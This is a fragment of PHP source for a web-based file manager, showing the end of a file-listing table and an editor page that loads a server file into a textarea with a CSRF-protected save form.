            <?php if ($edit_ok): ?>
                <a class="act" href="<?php echo fm_e(fm_self().'?p='.rawurlencode($cur_tok).'&edit='.rawurlencode($it['enc'])); ?>" title="Edit"><?php echo fm_icon('edit'); ?></a>
            <?php endif; ?>
            <a class="act" href="<?php echo fm_e(fm_self().'?dl=1&path='.rawurlencode($it['enc']).'&t='.$token); ?>" title="Download"><?php echo fm_icon('download'); ?></a>
        <?php endif; ?>
    </td>
</tr>
<?php endforeach; ?>
</tbody>
</table>
</div>

<div class="foot">
    <span id="fm-count"><?php echo count($items); ?> shown</span>
    <span id="fm-selcount"></span>
    <span>Filter: <input type="text" id="fm-filter" placeholder="type to filter..." style="width:150px;padding:4px 8px;border:1px solid var(--line);border-radius:5px;font-size:12px;background:var(--panel2);color:var(--ink)" autocomplete="off"></span>
    <span style="margin-left:auto;font-family:monospace;font-size:11px;color:var(--muted)">upload_max: <?php echo fm_e(ini_get('upload_max_filesize')); ?> · post_max: <?php echo fm_e(ini_get('post_max_size')); ?> · php <?php echo fm_e(PHP_VERSION); ?></span>
</div>
</div>
<?php fm_foot(); }

function fm_page_edit( string $file_tok, string $dir_abs ): void {
    $abs   = '' !== trim($file_tok) ? wmh_dec($file_tok) : '';
    $flash = fm_flash();
    if ( '' === $abs || !@is_file($abs) ) {
        fm_flash('File not found.', 'err');
        fm_redirect(fm_self() . '?p=' . rawurlencode(wmh_enc($dir_abs)));
    }
    $size    = (int)filesize($abs);
    $max     = (int)fm_cfg('max_edit', 2097152);
    $dir_tok = wmh_enc($dir_abs);
    $home_tok = wmh_enc(wmh_base_cwd());
    $token   = fm_token();
    $too_big = $size > $max;
    $content = ''; $binary = false;
    if ( !$too_big ) { $content = (string)@file_get_contents($abs); $binary = false !== strpos(substr($content,0,8000),"\0"); }

    fm_head('Edit — ' . basename($abs));
?>
<script>var CSRF_TOKEN=<?php echo json_encode($token); ?>;var CWD_TOK=<?php echo json_encode($dir_tok); ?>;var SELF_URL=<?php echo json_encode(fm_self()); ?>;</script>
<div class="wrap">
<div class="topbar">
    <h1><?php echo fm_icon('edit'); ?> <?php echo fm_e(basename($abs)); ?> <span id="fm-dirty" style="font-size:12px;color:var(--warn);font-weight:500"></span></h1>
    <div class="grow"></div>
    <a class="btn btn-sm" href="<?php echo fm_e(fm_self().'?p='.rawurlencode($home_tok)); ?>"><?php echo fm_icon('home'); ?> Home</a>
    <a class="btn btn-sm" href="<?php echo fm_e(fm_self().'?p='.rawurlencode($dir_tok)); ?>"><?php echo fm_icon('back'); ?> Back</a>
    <a class="btn btn-sm" href="<?php echo fm_e(fm_self().'?dl=1&path='.rawurlencode($file_tok).'&t='.$token); ?>"><?php echo fm_icon('download'); ?> Download</a>
</div>
<?php if ($flash): ?><div class="flash <?php echo fm_e($flash['type']); ?>"><?php echo fm_e($flash['msg']); ?></div><?php endif; ?>
<div class="ed-wrap">
    <div class="ed-head">
        <span style="font-family:monospace;font-size:12px;color:var(--muted)"><?php echo fm_e($abs); ?></span>
        <span class="chip"><?php echo fm_e(fm_perm($abs)); ?></span>
        <span class="chip"><?php echo fm_e(fm_size($size)); ?></span>
        <?php if (!is_writable($abs)): ?><span class="chip" style="color:var(--err)">read-only</span><?php endif; ?>
    </div>
    <?php if ($too_big): ?>
        <div class="flash info" style="margin:14px">File exceeds <?php echo fm_e(fm_size($max)); ?> edit limit. Download and edit locally.</div>
    <?php elseif ($binary): ?>
        <div class="flash info" style="margin:14px">Binary file — cannot display as text. Download it instead.</div>
    <?php else: ?>
        <form method="post" action="<?php echo fm_e(fm_self()); ?>">
            <input type="hidden" name="t" value="<?php echo fm_e($token); ?>">
            <input type="hidden" name="do" value="save">
            <input type="hidden" name="p" value="<?php echo fm_e($dir_tok); ?>">
            <input type="hidden" name="path" value="<?php echo fm_e($file_tok); ?>">
            <textarea id="fm-editor" name="content" spellcheck="false" wrap="off"><?php echo fm_e($content); ?></textarea>
            <div class="ed-foot">
                <span class="hint">Ctrl/Cmd+S saves · Tab inserts tab</span>
                <button class="btn btn-p" type="submit"><?php echo fm_icon('save'); ?> Save file</button>
            </div>
        </form>
    <?php endif; ?>
</div>
</div>
<?php fm_foot(); }
